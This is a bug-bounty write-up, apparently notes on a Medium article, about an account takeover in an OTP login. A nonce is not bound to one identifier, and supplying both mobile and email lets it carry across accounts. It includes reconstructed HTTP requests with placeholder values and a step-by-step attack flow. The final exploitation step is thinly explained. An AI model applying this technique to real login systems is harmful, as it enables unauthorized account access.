---
title: Account Takeover via Parameter Confusion in Login Authentication
tags:
- Cybersecurity
- Security
- Bug Bounty
- Account Takeover
- Authentication
- OTP
- Pentesting
published: '2026-08-27'
free: true
author: theemi
source_url: https://medium.com/@amirhosseinvhd/account-takeover-via-parameter-confusion-in-login-authentication-d32cd692b8db
freedium_url: https://freedium-mirror.cfd/https://medium.com/@amirhosseinvhd/account-takeover-via-parameter-confusion-in-login-authentication-d32cd692b8db
---

# Account Takeover via Parameter Confusion in Login Authentication

*Published Aug 27, 2026 · 5 min read · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. The original screenshots carried no readable request/response text beyond what the article already describes; the JSON below is reconstructed from that description, not copied from an image.

A login flow that looked simple at first — a phone number or an email, an OTP, and a "nonce" binding the two — turned out to let an attacker swap identifiers mid-flow and walk away with another user's authentication token.

### The Initial Login Request

The app lets users authenticate with either a **phone number** or an **email address**. The first request accepts one identifier and generates a dynamically created **"nonce"** — a GUID bound to the OTP that's about to be issued.

Reconstructed from the article's description (fig. 1):

```http
POST /auth/login HTTP/1.1
Content-Type: application/json

{"mobile": "<victim_or_test_number>"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"nonce": "<NONCE_GUID>"}
```

### The OTP Verification Request

After receiving the OTP, a second request sends the **nonce** and the **OTP** back. On success, the server returns an authentication token (fig. 2):

```http
POST /auth/verify HTTP/1.1
Content-Type: application/json

{"nonce": "<NONCE_GUID>", "otp": "<OTP_CODE>"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"token": "<AUTH_TOKEN>"}
```

At first glance, nothing unusual: standard OTP login.

### Looking for Something Interesting

The verification request relies only on the **nonce** and the **OTP** — it never carries the original identifier (phone or email) again. That raised the real question: what exactly is the nonce bound to? If it's tied only to the OTP, and not strictly to the identifier that started the flow, there might be a way to cross the boundary between different identifiers.

First idea tried: force the same nonce to be generated for **two different phone numbers** (a nonce collision). Several attempts, no luck — that path went nowhere.

### The Turning Point

The app supports two login identifiers — `mobile` and `email` — and normally expects **one at a time**. The next idea: break that assumption and send **both** in the same request.

```text
Normal:   mobile          -> Login -> nonce
Normal:   email           -> Login -> nonce
Tried:    mobile + email  -> Login -> nonce   (both params together)
```

Reconstructed request (fig. 3):

```http
POST /auth/login HTTP/1.1
Content-Type: application/json

{"email": "<attacker_email>", "mobile": "<attacker_mobile>"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"nonce": "<NONCE_GUID>"}
```

The OTP arrived on the **phone number** (the second parameter in the JSON body). That raised a question about how the backend actually handles the two identifiers internally.

Next test: resend the request with **only the email**, no mobile number at all (fig. 4):

```http
POST /auth/login HTTP/1.1
Content-Type: application/json

{"email": "<attacker_email>"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"nonce": "<NONCE_GUID>"}
```

The server generated the **exact same nonce** as before — now tied to the email-only flow, even though it had originally been issued for the mobile+email request. First major breakthrough: the same nonce could be reproduced across different identifier combinations.

### Testing OTP Reuse

New hypothesis: if the nonce is reusable across identifiers, is the OTP reusable too? Using only self-controlled test accounts, the OTP obtained through the **mobile** flow was submitted against the **email**-based verification tied to the same nonce/authentication state (fig. 5):

```http
POST /auth/verify HTTP/1.1
Content-Type: application/json

{"nonce": "<NONCE_GUID>", "otp": "<OTP_FROM_MOBILE_FLOW>"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"token": "<AUTH_TOKEN>"}
```

Accepted. Second major breakthrough: neither the nonce nor the OTP was strictly bound to a single login identifier.

```text
Confirmed authentication model (not the intended one):

  mobile  --\
             >-- shared nonce --> OTP --> verify --> token
  email   --/

Instead of:

  mobile -> nonce_A -> OTP_A -> verify_A -> token (mobile account)
  email  -> nonce_B -> OTP_B -> verify_B -> token (email account)
```

### Exploiting the Issue

With the behavior confirmed on controlled accounts, the final step was reproducing it with the **target account's** identifier: build the login request with both `mobile` and `email` (or the identifier swap shown above) so the generated nonce is not uniquely bound to one identifier, then submit the resulting nonce + OTP to the verification endpoint (fig. 6):

```http
POST /auth/verify HTTP/1.1
Content-Type: application/json

{"nonce": "<NONCE_GUID_FOR_VICTIM_FLOW>", "otp": "<OTP_CODE>"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"token": "<VICTIM_AUTH_TOKEN>"}
```

The server accepted the verification and returned a **valid token for the target account**. Using that token authenticated as the victim — full account takeover, no longer theoretical.

### Root Cause

The app supports two login identifiers (`email`, `mobile`), but when both parameters are supplied together, it generates a **single nonce** that can end up associated with either authentication context. The nonce was never uniquely bound to **one specific identifier and one authentication attempt**. The intended design was "login with email *or* phone" — the backend instead let both participate in the same authentication flow, so the same authentication state could be reproduced across the email and mobile parameters. Since the verification endpoint trusts only the nonce + OTP pair (never re-checking which identifier it belongs to), this parameter confusion let an attacker manipulate the flow into issuing a valid token for someone else's account.

### Impact

- Authentication bypass
- Unauthorized access to another user's account
- Valid session/token issuance for an account the attacker doesn't own
- Full account takeover

Not just a parameter-validation nit — the confused parameter handling directly broke the application's authentication boundary.

### Attack Flow (summary)

```text
1. Attacker sends login with mobile + email together
     -> server issues nonce (bound to both identifiers at once)
2. Attacker resends login with only the target's identifier
     -> server reuses/reissues the SAME nonce for that identifier
3. Attacker submits nonce + OTP to the verify endpoint
     -> server has no check tying nonce/OTP to a single identifier + single attempt
4. Server returns a valid auth token for the target account
     -> attacker authenticates as the victim: full account takeover
```
